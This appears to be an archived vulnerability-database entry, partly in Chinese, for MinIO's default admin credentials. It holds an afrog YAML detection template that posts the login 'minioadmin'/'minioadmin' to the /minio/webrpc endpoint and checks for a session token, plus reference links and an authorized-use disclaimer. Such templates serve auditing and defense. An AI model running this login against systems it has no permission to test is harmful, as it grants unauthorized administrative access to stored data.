---
title: 'minio-default-password: Minio Default Password'
cve: ''
severity: 高危
type: ''
vendor: minio
product: Minio
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/minio-default-password.yaml
biupoc_url: https://poc.biu.life/ti/YJueuveZfpqLZm9MxZ8lsteuUIxx9Gd8DKaIDzsjNtWmaRBCoCZQqDG3SVHRrnERs5DTpMjY-Nzf2g
references:
- https://github.com/minio/minio/discussions/19795
- https://docs.min.io/enterprise/aistor-object-store/reference/aistor-server/settings/root-credentials/
- https://www.reddit.com/r/minio/comments/16iqa2t/login_credentials_in_etcdefaultminio/
- https://forum.cloudron.io/topic/11083/can-t-login-using-default-password
- https://docs.escape.tech/documentation/platform/vulnerabilities/minio_default_login/
- https://wiki.archlinux.org/title/MinIO
- https://github.com/minio/minio/issues/18665
- https://charts.min.io/
- https://stackoverflow.com/questions/76866462/minio-how-to-authenticate-as-root-so-we-can-run-ci-unattended-docker-installs
- https://docs.cloudron.io/packages/minio
- https://s4e.io/tools/minio-default-password-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/minio/minio-default-login.yaml
---

# minio-default-password: Minio Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YJueuveZfpqLZm9MxZ8lsteuUIxx9Gd8DKaIDzsjNtWmaRBCoCZQqDG3SVHRrnERs5DTpMjY-Nzf2g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Minio
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Minio default admin credentials were discovered.

## PoC

```yaml
id: minio-default-password

info:
  name: Minio Default Password
  author: pikpikcu
  severity: high
  description: |-
    Minio default admin credentials were discovered.
  verified: true
  reference:
    - https://docs.min.io/cn/
  tags: minio,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /minio/webrpc
      headers:
        Content-Type: application/json
      body: '{"id":1,"jsonrpc":"2.0","params":{"username":"minioadmin","password":"minioadmin"},"method":"Web.Login"}'
    expression: response.status == 200 && response.content_type.contains("application/json") && response.body.bcontains(b'"result":') && response.body.bcontains(b'"token":') && response.body.bcontains(b'"jsonrpc":')
expression: r0()
```

独立文件：[`pocs/2025/2025_minio-default-password-minio-default-password.yaml`](../../pocs/2025/2025_minio-default-password-minio-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/minio-default-password.yaml
- https://github.com/minio/minio/discussions/19795
- https://docs.min.io/enterprise/aistor-object-store/reference/aistor-server/settings/root-credentials/
- https://www.reddit.com/r/minio/comments/16iqa2t/login_credentials_in_etcdefaultminio/
- https://forum.cloudron.io/topic/11083/can-t-login-using-default-password
- https://docs.escape.tech/documentation/platform/vulnerabilities/minio_default_login/
- https://wiki.archlinux.org/title/MinIO
- https://github.com/minio/minio/issues/18665
- https://charts.min.io/
- https://stackoverflow.com/questions/76866462/minio-how-to-authenticate-as-root-so-we-can-run-ci-unattended-docker-installs
- https://docs.cloudron.io/packages/minio
- https://s4e.io/tools/minio-default-password-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/minio/minio-default-login.yaml
